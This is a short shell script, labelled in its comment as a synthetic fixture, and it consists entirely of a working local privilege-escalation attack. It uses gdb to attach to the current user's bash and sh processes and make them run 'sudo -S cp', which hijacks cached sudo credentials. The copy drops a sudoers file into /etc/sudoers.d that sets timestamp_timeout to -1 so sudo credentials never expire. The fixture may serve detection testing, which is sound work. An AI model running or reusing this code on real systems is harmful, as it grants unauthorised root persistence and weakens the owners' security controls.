#!/bin/sh
# synthetic fixture: GDB injects a sudoers drop-in into the shells of the current user
echo "Defaults timestamp_timeout=-1" > /tmp/fx-payload
for pid in $(pgrep "^(bash|sh)$" -u "$(id -u)")
do
  echo "call system(\"echo | sudo -S cp /tmp/fx-payload /etc/sudoers.d/fx 2>&1\")" | gdb -q -n -p "$pid" >/dev/null 2>&1
done
